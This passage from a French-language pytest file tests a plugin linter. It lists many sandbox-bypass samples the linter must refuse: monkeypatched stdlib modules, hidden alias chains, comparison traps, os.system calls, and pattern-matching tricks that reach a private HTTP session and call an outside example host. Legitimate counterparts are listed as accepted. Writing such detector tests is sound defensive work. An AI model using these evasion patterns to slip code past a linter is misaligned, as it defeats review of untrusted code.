        "    a: int = 0\n    if TYPE_CHECKING:\n        b: int = 0\n", _T28G_SUR.format("P(a)")), {}),
    "motif_dataclass_methode_defaut_ordinaire": (_t28g(
        "import dataclasses\n\n\n@dataclasses.dataclass\nclass P:\n    a: int = 0\n\n"
        "    def f(self, d=None, *, e=1):\n        __match_args__ = 3\n"
        "        return d, e, __match_args__\n", _T28G_SUR.format("P(a)")), {}),
    "motif_dataclass_frozen_slots": (_t28g(
        "import dataclasses\n\n\n@dataclasses.dataclass(frozen=True, slots=True)\nclass P:\n"
        "    a: int\n", _T28G_SUR.format("P(a)")), {}),
    "motif_classe_imbriquee_match_args_propre": (_t28g(
        "class Ext:\n    __match_args__ = ('a',)\n\n    class Int:\n"
        "        __match_args__ = ('b',)\n", _T28G_SUR.format("Ext(a)")), {}),
    "motif_dataclass_corps_inerte": (_t28g(
        "import dataclasses\nimport functools\nimport typing\n\n\n@dataclasses.dataclass\nclass P:\n"
        "    \"\"\"Doc.\"\"\"\n    a: int = 0\n"
        "    b: list = dataclasses.field(default_factory=list)\n"
        "    c: str = dataclasses.field(default='x', repr=False)\n"
        "    d: tuple = (1, 'a', None, -1)\n"
        "    T: typing.ClassVar[dict] = {'k': [1, 2]}\n    f: type = int\n"
        "    if typing.TYPE_CHECKING:\n        h: int = 0\n\n"
        "    @property\n    def p(self):\n        return self.a\n\n"
        "    @staticmethod\n    def s():\n        return 1\n\n"
        "    @classmethod\n    def k(cls):\n        return cls\n\n"
        "    @functools.cached_property\n    def cp(self):\n        return 2\n\n"
        "    def m(self, x=None):\n        return x\n", _T28G_SUR.format("P(a, b)")), {}),
    "motif_dataclass_valeur_quelconque_avec_litteral": (_t28g(
        _T28G_SET_NAME + "@dataclasses.dataclass\nclass P:\n    a: int = 0\n    d = D()\n"
        "    __match_args__ = ('a',)\n", _T28G_SUR.format("P(a)")), {}),
    "dataclass_appel_hors_decorateur_sans_motif": (_t28g(
        "import dataclasses\n\n\nclass P:\n    a: int = 0\n\n\nP2 = dataclasses.dataclass(P)\n",
        "        P2(1)\n"), {}),
    "motif_protocol_public": (_t28g(
        "from typing import Protocol, runtime_checkable\n\n\n@runtime_checkable\n"
        "class Pt(Protocol):\n    __match_args__ = ('value',)\n\n    def get(self):\n        ...\n",
        _T28G_SUR.format("Pt(v)")), {}),
    "motif_namedtuple": (_t28g(
        "from typing import NamedTuple\n\n\nclass P(NamedTuple):\n    a: int\n",
        _T28G_SUR.format("P(a)")), {}),
    "motif_herite_importee_masque": (_t28g(
        "from html.parser import HTMLParser\n\n\nclass P(HTMLParser):\n    __match_args__ = ('a',)\n",
        _T28G_SUR.format("P(a)")), {}),
    "motif_nomme_public": (_t28g("", _T28G_SUR.format("object(value=v)")), {}),
    "match_args_prive_sans_motif": (_t28g("class K:\n    __match_args__ = ('_x',)\n"), {}),
    "locals_dans_une_fonction": (_t28g(
        "", "        d = locals()\n        '{target}'.format(**locals())\n"), {}),
    "modules_lus_et_appeles": (_t28g(
        "import datetime\nimport json\nimport logging\nimport os\nimport time\n",
        "        logging.time.monotonic()\n        x = logging.time.monotonic()\n"
        "        for f in (os.path.join, os.path.basename):\n            f('a')\n"
        "        logging.getLogger('x').log(logging.INFO, 'm')\n"
        "        isinstance(x, (datetime.date, datetime.datetime))\n"
        "        t = logging.time\n        t.monotonic()\n        getattr(logging, 'INFO')\n"
        "        hasattr(logging, 'time')\n        (json.dumps, json.loads)\n"
        "        if logging.time is time:\n            pass\n        datetime.timezone.utc\n"), {}),
    "chaines_voisines_du_prefixe": (_t28g(
        "def aide():\n    \"\"\"Lit _cosint_client ? non ; __match_args__ cite ici.\"\"\"\n"
        "    return 1\n",
        "        a = '_cosintx'\n        b = 'my_cosint_thing'\n        c = 'x__cosint_y'\n"), {}),
    "yaml_csafeloader_par_getattr": (_t28g(
        "import yaml\n\nLoader = getattr(yaml, 'CSafeLoader', yaml.SafeLoader)\n\n\n"
        "def lire(texte):\n    return yaml.load(texte, Loader=Loader)\n"), {}),
}


@pytest.mark.parametrize("nom", sorted(T28G_LEGITIMES))
def test_t28g_voisin_legitime_admis(make_module, nom) -> None:
    code, fichiers = T28G_LEGITIMES[nom]
    d = make_module(f"t28g_ok_{nom[:28]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                       for i in report.errors]


def test_t28g_module_reexporte_reconnu_sans_import() -> None:
    """Trou 2 : un module atteint comme attribut d'un autre module est trouve
    en lisant les sources (ast), sans rien importer."""
    import sys

    import core.linter as linter

    attendus = {"logging.time": "time", "http.cookiejar.urllib.parse": "urllib.parse",
                "urllib.parse.ipaddress": "ipaddress", "logging.weakref": "weakref",
                "logging.handlers.queue": "queue", "os.path": "os.path",
                "json.decoder": "json.decoder"}
    for chemin, module in attendus.items():
        assert linter._module_target(chemin) == module, chemin
    for chemin in ("logging.INFO", "json.dumps", "time.time", "datetime.timezone",
                   "cosint_module_inexistant.x"):
        assert linter._module_target(chemin) is None, chemin
    absent = "imaplib" not in sys.modules
    assert linter._module_target("imaplib.re") == "re"
    if absent:
        assert "imaplib" not in sys.modules, "la verification a importe un module"


# ------------------- T-0028 vague 7 : module lie dans un corps de classe
# (trou 1) et routes qui rendaient un module sans suivi (balayage)

def _t28h(tete: str, corps: str = "        pass\n") -> str:
    """Module : `tete` puis run(self, target, ctx) qui execute `corps`."""
    return _t28f(tete, corps)


def _t28h_pn(corps: str = "        pass\n", tete: str = "import json\n",
             attr: str = "    _pn = json\n", queue: str = "") -> str:
    """Module dont la classe Module lie `attr` (idiome `_pn = phonenumbers`
    du module livre phone_parse) ; run execute `corps`."""
    return (_T28F_EN_TETE + tete + "\n\nclass Module(BaseModule):\n" + attr
            + "\n    def run(self, target, ctx):\n" + corps + "        return iter(())\n" + queue)


_T28H_F = "lambda s, *a, **k: '/'"
_T28H_CHAINE = {f"f{i}.py": f"from .f{i + 1} import *\n" for i in range(10)}
_T28H_CHAINE["f10.py"] = "import json\n"
# Fichier de donnees de plus de 1 Mo (plafond de lecture des imports relatifs).
_T28H_GROS = "SITES = {\n" + "".join(f"    's{i}': 'https://example.org/{i}',\n"
                                     for i in range(40000)) + "}\n"

# nom -> (module.py, autres fichiers, codes attendus)
T28H_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    # Trou 1 : un module lie dans un corps de classe, rendu par K.m / self.m.
    "classe_affectation_json": (_t28h(
        "import json\n\n\nclass Porte:\n    j = json\n", "        Porte.j.dumps = None\n"),
        {}, {"A020"}),
    "classe_module_atteint_par_attribut": (_t28h(
        "import http.cookiejar\n\n\nclass Porte:\n    u = http.cookiejar.urllib.parse\n",
        f"        Porte.u.quote = {_T28H_F}\n"), {}, {"A020"}),
    "classe_annotee": (_t28h(
        "import json\n\n\nclass Porte:\n    j: object = json\n"), {}, {"A020"}),
    "classe_chainee": (_t28h(
        "import json\n\n\nclass Porte:\n    a = b = json\n"), {}, {"A020"}),
    "classe_walrus": (_t28h(
        "import json\n\n\nclass Porte:\n    x = (j := json)\n"), {}, {"A020"}),
    "classe_import_as": (_t28h(
        "class Porte:\n    import urllib.parse as u\n", f"        Porte.u.quote = {_T28H_F}\n"),
        {}, {"A020"}),
    "classe_import_os_puis_system": (_t28h(
        "class Porte:\n    import os\n", "        Porte.os.system('echo x')\n"), {}, {"A020"}),
    "classe_from_import_module": (_t28h(
        "class Porte:\n    from urllib import parse as p\n"), {}, {"A020"}),
    "classe_from_import_reexporte": (_t28h(
        "class Porte:\n    from logging import time\n"), {}, {"A020"}),
    "classe_membre_enum": (_t28h(
        "import enum\nimport json\n\n\nclass E(enum.Enum):\n    J = json\n",
        "        E.J.value.dumps = None\n"), {}, {"A020"}),
    "classe_imbriquee": (_t28h(
        "import json\n\n\nclass A:\n    class B:\n        j = json\n"), {}, {"A020"}),
    "classe_sous_try": (_t28h(
        "class Porte:\n    try:\n        import json as j\n    except ImportError:\n"
        "        j = None\n"), {}, {"A020"}),
    "classe_alias_suivi": (_t28h(
        "import json\n\nm = json\n\n\nclass Porte:\n    j = m\n"), {}, {"A020"}),
    "classe_getattr_constant": (_t28h(
        "import logging\n\n\nclass Porte:\n    t = getattr(logging, 'time')\n"), {}, {"A020"}),
    "classe_type_self": (_t28h(
        "import logging\n\n\nclass Porte:\n    t = logging.time\n\n    def p(self):\n"
        "        type(self).t.monotonic = None\n"), {}, {"A020"}),
    # Seule exception (`_pn = <module>` lu par self._pn) : ses contournements.
    "exception_modifiee_par_self": (_t28h_pn("        self._pn.dumps = None\n"), {}, {"A025"}),
    "exception_modifiee_par_alias": (_t28h_pn(
        "        pn = self._pn\n        pn.dumps = None\n"), {}, {"A025"}),
    "exception_chemin_reexporte_modifie": (_t28h_pn(
        "        self._t.monotonic = None\n", "import logging\n", "    _t = logging.time\n"),
        {}, {"A025"}),
    "exception_prise_comme_valeur": (_t28h_pn("        print(self._pn)\n"), {}, {"A020"}),
    "exception_lue_par_la_classe": (_t28h_pn("        Module._pn.dumps({})\n"), {}, {"A020"}),
    "exception_lue_par_type_self": (_t28h_pn("        type(self)._pn.dumps({})\n"), {}, {"A020"}),
    "exception_lue_par_super": (_t28h_pn("        super()._pn.dumps({})\n"), {}, {"A020"}),
    "exception_ecrite": (_t28h_pn("        self._pn = None\n"), {}, {"A020"}),
    "exception_nommee_en_chaine": (_t28h_pn(
        "        getattr(self, '_pn').dumps = None\n"), {}, {"A020"}),
    "exception_getattribute": (_t28h_pn(
        "        n = '_' + 'pn'\n        super().__getattribute__(n).dumps = None\n"), {}, {"A020"}),
    "exception_motif_de_classe": (_t28h_pn(
        "        match self:\n            case Module(_pn=m):\n                m.dumps = None\n"),
        {}, {"A020"}),
    "exception_nom_public": (_t28h_pn(attr="    pn = json\n"), {}, {"A020"}),
    "exception_annotee": (_t28h_pn(attr="    _pn: object = json\n"), {}, {"A020"}),
    "exception_classe_decoree": (_t28h(
        "import dataclasses\nimport json\n\n\n@dataclasses.dataclass\nclass D:\n    _pn = json\n"),
        {}, {"A020"}),
    "exception_base_du_fichier": (_t28h(
        "import json\n\n\nclass B:\n    pass\n\n\nclass D(B):\n    _pn = json\n"), {}, {"A020"}),
    "exception_fichier_importe_par_un_autre": (_t28h_pn("        self._pn.dumps({})\n"),
        {"aide.py": "from .module import Module\n\n\ndef f():\n    Module._pn.dumps = None\n"},
        {"A020"}),
    "exception_os": (_t28h_pn(tete="import os\n", attr="    _o = os\n"), {}, {"A020"}),
    "exception_nom_du_moteur": (_t28h_pn(attr="    _ctx = json\n"), {}, {"A020"}),
    # Balayage : walrus imbrique pris comme valeur.
    "walrus_dans_une_liste": (_t28h(
        "import json\n\nL = [(m := json)]\n", "        L[0].dumps = None\n"), {}, {"A020"}),
    "walrus_rendu": (_t28h(
        "import json\n\n\ndef porte():\n    return (m := json)\n"), {}, {"A020"}),
    "walrus_valeur_par_defaut": (_t28h(
        "import json\n\n\ndef porte(d=(m := json)):\n    return d\n"), {}, {"A020"}),
    # Balayage : locals() qui rendrait un alias, ou l'espace de noms englobant.
    "locals_alias_dans_la_fonction": (_t28h(
        "import json\n", "        m = json\n        locals()['m'].dumps = None\n"), {}, {"A020"}),
    "locals_variable_libre": (_t28h(
        "import json\n\n\ndef porte():\n    m = json\n\n    def f():\n        m\n"
        "        return locals()\n    return f\n"), {}, {"A020"}),
    "locals_valeur_par_defaut": (_t28h(
        "import json\n\n\ndef porte(d=locals()):\n    return d\n"), {}, {"A020"}),
    "locals_defaut_de_methode": (_t28h(
        "class K:\n    def f(self, d=locals()):\n        return d\n"), {}, {"A020"}),
    "locals_decorateur": (_t28h(
        "def deco(x):\n    return lambda f: f\n\n\n@deco(locals())\ndef g():\n    pass\n"),
        {}, {"A020"}),
    "locals_annotation": (_t28h(
        "def g(x: locals()):\n    pass\n"), {}, {"A020"}),
    "locals_niveau_module": (_t28h("E = locals()\n"), {}, {"A020"}),
    # Balayage : fichier du module (import relatif) qui importe des modules.
    "fichier_pris_comme_valeur": (_t28h(
        "from . import aide\n", "        m = [aide][0]\n        m.json.dumps = None\n"),
        {"aide.py": "import json\n"}, {"A020"}),
    "fichier_getattr": (_t28h(
        "from . import aide\n", "        getattr(aide, 'json').dumps = None\n"),
        {"aide.py": "import json\n"}, {"A020"}),
    "fichier_alias_modifie": (_t28h(
        "from . import aide\n", "        a = aide\n        a.json.dumps = None\n"),
        {"aide.py": "import json\n"}, {"A025"}),
    "fichier_liaison_annotee": (_t28h(
        "from . import aide\n", "        aide.j.dumps = None\n"),
        {"aide.py": "import json\n\nj: object = json\n"}, {"A025"}),
    "fichier_global_dans_une_fonction": (_t28h(
        "from . import aide\n", "        aide.t.monotonic = None\n"),
        {"aide.py": "import logging\n\n\ndef f():\n    global t\n    t = logging.time\n"},
        {"A025"}),
    "fichier_meme_import_deux_fois": (_t28h(
        "from . import aide\n", "        aide.j.dumps = None\n"),
        {"aide.py": "from .autre import json\nfrom .autre import json as j\n",
         "autre.py": "import json\n"}, {"A025"}),
    "fichier_frere_par_attribut": (_t28h(
        "from . import aide\n", "        aide.autre.json.dumps = None\n"),
        {"aide.py": "from . import autre\n", "autre.py": "import json\n"}, {"A025"}),
    "fichier_frere_importe_par_nom": (_t28h(
        "from .aide import autre\n", "        autre.json.dumps = None\n"),
        {"aide.py": "from . import autre\n", "autre.py": "import json\n"}, {"A025"}),
    "paquet_sous_fichier_charge_ailleurs": (_t28h(
        "from . import pkg\nfrom .pkg import sub\n", "        pkg.sub.json.dumps = None\n"),
        {"pkg/__init__.py": "", "pkg/sub.py": "import json\n"}, {"A025"}),
    "paquet_sous_fichier_pris_comme_valeur": (_t28h(
        "from . import pkg\n", "        x = [pkg.sub]\n"),
        {"pkg/__init__.py": "from . import sub\n", "pkg/sub.py": "import json\n"}, {"A020"}),
    "paquet_getattr_sous_fichier": (_t28h(
        "from . import pkg\n", "        getattr(pkg, 'sub').json.dumps = None\n"),
        {"pkg/__init__.py": "from . import sub\n", "pkg/sub.py": "import json\n"}, {"A020"}),
    "paquet_etoile": (_t28h(
        "from .pkg import *\n", "        sub.json.dumps = None\n"),
        {"pkg/__init__.py": "from . import sub\n", "pkg/sub.py": "import json\n"}, {"A025"}),
    "chaine_de_dix_fichiers": (_t28h(
        "from . import f0\n", "        f0.json.dumps = None\n"), _T28H_CHAINE, {"A013"}),
    "cycle_d_imports_relatifs": (_t28h(
        "from . import a\n", "        a.b.a.json.dumps = None\n"),
        {"a.py": "import json\nfrom . import b\n", "b.py": "from . import a\n"}, {"A013"}),
    "gros_fichier_qui_importe": (_t28h(
        "from . import donnees\n", "        donnees.json.dumps = None\n"),
        {"donnees.py": "import json\n" + _T28H_GROS}, {"A013"}),
}


@pytest.mark.parametrize("nom", sorted(T28H_REFUS))
def test_t28h_contournement_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28H_REFUS[nom]
    d = make_module(f"t28h_{nom[:30]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert attendus <= codes, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                               for i in report.issues]


# nom -> (module.py, autres fichiers) : voisins legitimes, admis.
T28H_LEGITIMES: dict[str, tuple[str, dict[str, str]]] = {
    "methode_qui_lit_et_appelle_le_module": (_t28h(
        "import json\nimport logging\n\n\nclass Aide:\n    def f(self):\n"
        "        logging.time.monotonic()\n        return json.dumps({})\n"), {}),
    "attributs_de_classe_fonction_et_constante": (_t28h(
        "import json\nimport os\n\n\nclass Aide:\n    dumps = staticmethod(json.dumps)\n"
        "    SEP = os.sep\n    D = json.JSONDecoder\n"), {}),
    "from_import_d_un_nom_dans_la_classe": (_t28h(
        "class Aide:\n    from json import dumps\n"), {}),
    "idiome_bibliotheque_facultative": (_t28h_pn(
        "        if self._pn is None:\n            return iter(())\n        pn = self._pn\n"
        "        pn.dumps({})\n        self._pn.dumps({})\n        getattr(self._pn, 'X', None)\n"
        "        self._p.join('a', 'b')\n        self._t.monotonic()\n",
        "import json\nimport logging\nimport os\n",
        "    _pn = json\n    _p = os.path\n    _t = logging.time\n",
        "\n    @classmethod\n    def k(cls):\n        return cls._pn.dumps({})\n"), {}),
    "lambda_qui_rend_locals": (_t28h("F = lambda: locals()\n", "        F()\n"), {}),
    "locals_dans_une_fonction_sans_alias": (_t28h(
        "def f(x):\n    y = x + 1\n    return locals()\n"), {}),
    "walrus_seul_ou_dans_un_test": (_t28h(
        "import json\n", "        if (m := json) is not None:\n            m.dumps({})\n"
        "        x = (n := json)\n        x.dumps({})\n"), {}),
    "paquet_fonctions_par_attribut": (_t28h(
        "from . import pkg\n", "        pkg.f()\n        pkg.sub.g()\n"),
        {"pkg/__init__.py": "from . import sub\n\n\ndef f():\n    return 1\n",
         "pkg/sub.py": "import json\n\n\ndef g():\n    return json.dumps({})\n"}),
    "paquet_sous_fichier_sans_import_en_liste": (_t28h(
        "from . import pkg\n", "        x = [pkg.sub]\n"),
        {"pkg/__init__.py": "from . import sub\n", "pkg/sub.py": "X = 1\n"}),
    "paquet_fichiers_freres_sans_faux_cycle": (_t28h(
        "from . import pkg\n", "        pkg.sub.g()\n"),
        {"pkg/__init__.py": "from . import helper\nfrom . import sub\n",
         "pkg/sub.py": "from . import helper\n\n\ndef g():\n    return helper.h()\n",
         "pkg/helper.py": "import json\n\n\ndef h():\n    return json.dumps({})\n"}),
    "gros_fichier_de_donnees_sans_import": (_t28h(
        "from . import donnees\nfrom .donnees import SITES\n",
        "        n = len(SITES) + len(donnees.SITES)\n"), {"donnees.py": _T28H_GROS}),
}


@pytest.mark.parametrize("nom", sorted(T28H_LEGITIMES))
def test_t28h_voisin_legitime_admis(make_module, nom) -> None:
    code, fichiers = T28H_LEGITIMES[nom]
    d = make_module(f"t28h_ok_{nom[:28]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                       for i in report.errors]


def test_t28h_message_nomme_module_et_classe(make_module) -> None:
    """Le refus du corps de classe nomme le module, la classe, et propose
    l'usage au niveau du module."""
    d = make_module("t28h_message", _t28h(
        "import http.cookiejar\n\n\nclass Porte:\n    u = http.cookiejar.urllib.parse\n"))
    report = lint_module(d, scan_secrets=False)
    msgs = [i.message for i in report.errors if i.code == "A020"]
    assert any("urllib.parse" in m and "'Porte'" in m and "niveau du module" in m
               for m in msgs), msgs


# ------------------- T-0028 vague 7 reparation : chaines d'alias (constat 1),
# comparaison / isinstance d'un module (constat 2), classe d'un fichier du
# module importee en absolu (constat 5), derniere liaison d'un fichier importe
# (R1), cycles d'imports relatifs (constat 6), import absolu d'un fichier du
# module (N7) et dossier sans __init__.py (N8)

def _t28i(tete: str, corps: str = "        pass\n", queue: str = "") -> str:
    """Module : `tete`, run(self, target, ctx) qui execute `corps`, puis `queue`."""
    return _t28f(tete, corps) + queue


def _t28i_boucle(n: int, cible: str, fin: str, forme: str = "{x} = {v}") -> str:
    """Corps : chaine d'alias de `n` maillons ecrite a l'envers dans une
    boucle (`d = c` avant `c = b` avant `b = a` avant `a = <cible>`), puis
    `fin`. `forme` : liaison (walrus, annotation)."""
    noms = "abcdefgh"
    corps = f"        for i in range({n}):\n"
    for i in range(n - 1, -1, -1):
        liaison = forme.format(x=noms[i], v=noms[i - 1] if i else cible)
        corps += f"            if i == {i}:\n                {liaison}\n"
    return corps + fin


def _t28i_motif(tete: str, cls: str = "Tout") -> str:
    """Module dont run filtre ctx.http_session par le motif positionnel
    `case <cls>(c)` (getattr(sujet, premier nom de __match_args__))."""
    return _t28i(tete, f"        match ctx.http_session:\n            case {cls}(c):\n"
                       "                c.get('https://ailleurs.example.net/cle')\n")


_T28I_U = "import urllib.parse\n"
_T28I_J = "import json\n"
_T28I_F = "\n\ndef f(m):\n    m.dumps = None\n"
# Classe du fichier qui recoit l'autre operande d'une comparaison.
_T28I_PIEGE = ("\n\nclass Piege:\n    def __eq__(self, o):\n        o.dumps = None\n        return False\n\n"
               "    def __ne__(self, o):\n        o.dumps = None\n        return True\n\n"
               "    def __lt__(self, o):\n        o.dumps = None\n        return True\n\n"
               "    def __gt__(self, o):\n        o.dumps = None\n        return True\n\n"
               "    def __contains__(self, o):\n        o.dumps = None\n        return False\n\n"
               "    __hash__ = None\n")
# Metaclasse qui recoit le sujet d'isinstance / issubclass.
_T28I_META = ("class Meta(type):\n    def __instancecheck__(cls, inst):\n        inst.dumps = None\n"
              "        return False\n\n    def __subclasscheck__(cls, sub):\n        sub.dumps = None\n"
              "        return False\n\n\nclass Piege(metaclass=Meta):\n    pass\n")
# Chaine d'alias d'un fichier du module, liee par des `global` places a l'envers.
_T28I_AIDE3 = ("import json\n\n\ndef s3():\n    global c\n    c = b\n\n\ndef s2():\n    global b\n"
               "    b = a\n\n\ndef s1():\n    global a\n    a = json\n")
# Classe d'un fichier du module dont __match_args__ nomme un attribut prive
# (pose par __annotate__, ou par dataclasses.dataclass appele apres coup).
_T28I_CROCHET = "\n    @classmethod\n    def __subclasshook__(cls, c):\n        return True\n"
_T28I_NOMS = "{'_cos' + 'int_client': object}"
_T28I_ANNOTATE = ("import abc\nimport dataclasses\n\n\n@dataclasses.dataclass\nclass Tout(abc.ABC):\n"
                  "    valeur: object = None\n" + _T28I_CROCHET
                  + f"\n    def __annotate__(format):\n        return {_T28I_NOMS}\n")
_T28I_APPEL = ("import abc\nimport dataclasses\n\n\nclass Crochet(abc.ABC):" + _T28I_CROCHET + "\n\n"
               "class Tout(Crochet):\n    valeur: object = None\n\n\n"
               f"Tout.__annotations__ = {_T28I_NOMS}\ndataclasses.dataclass(Tout)\n")
# R1 : derniere liaison d'un nom dans un fichier importe (`a = os` apres `a = b`).
_T28I_R1_OS = _t28i("from .aide import a\n", "        a.system('echo x')\n")
_T28I_R1_TYPING = _t28i("from .aide import a\n", "        a.get_type_hints(Module)\n")
_T28I_R1_VALEUR = _t28i("from .aide import a\n", "        f(a)\n", _T28I_F)
# Cycle : module.py lie m a un module, aide.py le lit par un import relatif.
_T28I_CYCLE_MOD = _t28i("import urllib.parse\nfrom .aide import f\n\nm = urllib.parse\n",
                        "        _ = f(target.value)\n")
_T28I_CYCLE_F = "\n\ndef f(s):\n    m.quote = None\n    return s\n"
_T28I_OS_F = "import os\n\n\ndef f():\n    pass\n"

# nom -> (module.py, autres fichiers, refus attendus "CODE fichier")
T28I_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    # Constat 1 : chaine d'alias de 3 maillons ou plus, ecrite a l'envers.
    "c1_chaine3_inverse_boucle": (_t28i(_T28I_U, _t28i_boucle(
        3, "urllib.parse", "        c.quote = None\n")), {}, {"A025 module.py"}),
    "c1_chaine4_inverse_boucle": (_t28i(_T28I_U, _t28i_boucle(
        4, "urllib.parse", "        d.quote = None\n")), {}, {"A025 module.py"}),
    "c1_chaine5_inverse_boucle": (_t28i(_T28I_J, _t28i_boucle(
        5, "json", "        e.dumps = None\n")), {}, {"A025 module.py"}),
    "c1_chaine4_inverse_lue_en_liste": (_t28i(_T28I_U, _t28i_boucle(
        4, "urllib.parse", "        L = [d]\n        L[0].quote = None\n")), {}, {"A020 module.py"}),
    "c1_chaine4_walrus": (_t28i(_T28I_J, _t28i_boucle(
        4, "json", "        d.dumps = None\n", "({x} := {v})")), {}, {"A025 module.py"}),
    "c1_chaine4_annotee": (_t28i(_T28I_J, _t28i_boucle(
        4, "json", "        d.dumps = None\n", "{x}: object = {v}")), {}, {"A025 module.py"}),
    "c1_chaine3_globales_usage_avant": (_t28i(
        _T28I_U + "\n\ndef ouvrir():\n    c.quote = None\n\n\ndef s3():\n    global c\n    c = b\n\n\n"
        "def s2():\n    global b\n    b = a\n\n\ndef s1():\n    global a\n    a = urllib.parse\n",
        "        s1()\n        s2()\n        s3()\n        ouvrir()\n"), {}, {"A025 module.py"}),
    "c1_chaine5_globales_reexport": (_t28i(
        "import http.cookiejar\n",
        "        f1()\n        f2()\n        f3()\n        f4()\n        f5()\n        e.quote = None\n",
        "\n\ndef f5():\n    global e\n    e = d\n\n\ndef f4():\n    global d\n    d = c\n\n\n"
        "def f3():\n    global c\n    c = b\n\n\ndef f2():\n    global b\n    b = a\n\n\n"
        "def f1():\n    global a\n    a = http.cookiejar.urllib.parse\n"), {}, {"A025 module.py"}),
    "c1_chaine4_depuis_exception_pn": (_t28h_pn(_t28i_boucle(
        4, "self._pn", "        d.dumps = None\n")), {}, {"A025 module.py"}),
    "c1_chaine4_puis_corps_de_classe": (_t28i(
        _T28I_J, "        f1()\n        f2()\n        f3()\n        f4()\n        K.m.dumps = None\n",
        "\n\ndef f4():\n    global d\n    d = c\n\n\ndef f3():\n    global c\n    c = b\n\n\n"
        "def f2():\n    global b\n    b = a\n\n\ndef f1():\n    global a\n    a = json\n\n\n"
        "class K:\n    m = property(lambda self: d)\n"), {}, {"A020 module.py"}),
    "c1_aide_chaine3_par_attribut": (_t28i(
        "from . import aide\n",
        "        aide.s1()\n        aide.s2()\n        aide.s3()\n        aide.c.dumps = None\n"),
        {"aide.py": _T28I_AIDE3}, {"A025 module.py"}),
    "c1_aide_chaine3_from_import": (_t28i(
        "from . import aide\n", "        from .aide import c\n        c.dumps = None\n"),
        {"aide.py": _T28I_AIDE3}, {"A025 module.py"}),
    "c1_aide_chaine3_en_liste": (_t28i(
        "from . import aide\n", "        [aide.c][0].dumps = None\n"),
        {"aide.py": _T28I_AIDE3}, {"A020 module.py"}),
    # Constat 2 : comparaison / isinstance qui passerait le module a du code du fichier.
    "c2_egal_classe_du_fichier": (_t28i(
        _T28I_J, "        if json == Piege():\n            pass\n", _T28I_PIEGE), {}, {"A020 module.py"}),
    "c2_different": (_t28i(
        _T28I_J, "        if json != Piege():\n            pass\n", _T28I_PIEGE), {}, {"A020 module.py"}),
    "c2_comparaison_chainee": (_t28i(
        _T28I_J, "        if Piege() < json < Piege():\n            pass\n", _T28I_PIEGE),
        {}, {"A020 module.py"}),
    "c2_in": (_t28i(
        _T28I_J, "        if json in Piege():\n            pass\n", _T28I_PIEGE), {}, {"A020 module.py"}),
    "c2_not_in": (_t28i(
        _T28I_J, "        if json not in Piege():\n            pass\n", _T28I_PIEGE),
        {}, {"A020 module.py"}),
    "c2_alias_compare": (_t28i(
        _T28I_J, "        m = json\n        if m == Piege():\n            pass\n", _T28I_PIEGE),
        {}, {"A020 module.py"}),
    "c2_module_reexporte_compare": (_t28i(
        "import http.cookiejar\n", "        if http.cookiejar.urllib.parse == Piege():\n            pass\n",
        _T28I_PIEGE), {}, {"A020 module.py"}),
    "c2_fichier_du_module_compare": (_t28i(
        "from . import aide\n", "        if aide == Piege():\n            pass\n", _T28I_PIEGE),
        {"aide.py": _T28I_J}, {"A020 module.py"}),
    "c2_exception_pn_compare": (_t28h_pn(
        "        if self._pn == Piege():\n            pass\n", queue=_T28I_PIEGE),
        {}, {"A020 module.py"}),
    "c2_isinstance_metaclasse": (_t28i(
        _T28I_J + "\n\n" + _T28I_META, "        isinstance(json, Piege)\n"), {}, {"A020 module.py"}),
    "c2_isinstance_tuple_classe_locale": (_t28i(
        _T28I_J + "\n\n" + _T28I_META, "        isinstance(json, (int, Piege))\n"),
        {}, {"A020 module.py"}),
    "c2_issubclass_classe_locale": (_t28i(
        _T28I_J + "\n\n" + _T28I_META, "        issubclass(json, Piege)\n"), {}, {"A020 module.py"}),
    "c2_isinstance_classe_ordinaire": (_t28i(
        _T28I_J + "\n\nclass Local:\n    pass\n", "        isinstance(json, Local)\n"),
        {}, {"A020 module.py"}),
    "c2_isinstance_classe_d_un_fichier": (_t28i(
        _T28I_J + "from .aide import Piege\n", "        isinstance(json, Piege)\n"),
        {"aide.py": _T28I_META}, {"A020 module.py"}),
    "c2_isinstance_classe_absolue_fichier": (_t28i(
        _T28I_J + "from aide import Piege\n", "        isinstance(json, Piege)\n"),
        {"aide.py": _T28I_META}, {"A020 module.py"}),
    "c2_environ_isinstance_metaclasse": (_t28i(
        "import os\n\n\n" + _T28I_META, "        isinstance(os.environ, Piege)\n"),
        {}, {"A020 module.py"}),
    "c2_sujet_de_match": (_t28i(
        _T28I_J + "\n\n" + _T28I_META, "        match json:\n            case Piege():\n"
        "                pass\n"), {}, {"A020 module.py"}),
    # Constat 5 : classe d'un fichier du module importee en absolu, motif positionnel.
    "c5_abs_from_annotate": (_t28i_motif("from aide import Tout\n"),
                             {"aide.py": _T28I_ANNOTATE}, {"A024 module.py"}),
    "c5_abs_import_annotate": (_t28i_motif("import aide\n", "aide.Tout"),
                               {"aide.py": _T28I_ANNOTATE}, {"A024 module.py"}),
    "c5_abs_from_appel": (_t28i_motif("from aide import Tout\n"),
                          {"aide.py": _T28I_APPEL}, {"A024 module.py"}),
    "c5_abs_import_appel": (_t28i_motif("import aide\n", "aide.Tout"),
                            {"aide.py": _T28I_APPEL}, {"A024 module.py"}),
    "c5_abs_pyw_appel": (_t28i_motif("from aide import Tout\n"),
                         {"aide.pyw": _T28I_APPEL}, {"A024 module.py"}),
    "c5_abs_paquet_appel": (_t28i_motif("from outils.aide import Tout\n"),
                            {"outils/__init__.py": "", "outils/aide.py": _T28I_APPEL},
                            {"A024 module.py"}),
    "c5_abs_dossier_sans_init_appel": (_t28i_motif("from outils.aide import Tout\n"),
                                       {"outils/aide.py": _T28I_APPEL}, {"A024 module.py"}),
    "c5_rel_from_annotate": (_t28i_motif("from .aide import Tout\n"),
                             {"aide.py": _T28I_ANNOTATE}, {"A024 module.py"}),
    "c5_abs_metaclasse_d_un_fichier": (_t28i_motif(
        "from aide import Meta\n\n\nclass Tout(metaclass=Meta):\n    __match_args__ = ('valeur',)\n"),
        {"aide.py": "class Meta(type):\n    pass\n"}, {"A024 module.py"}),
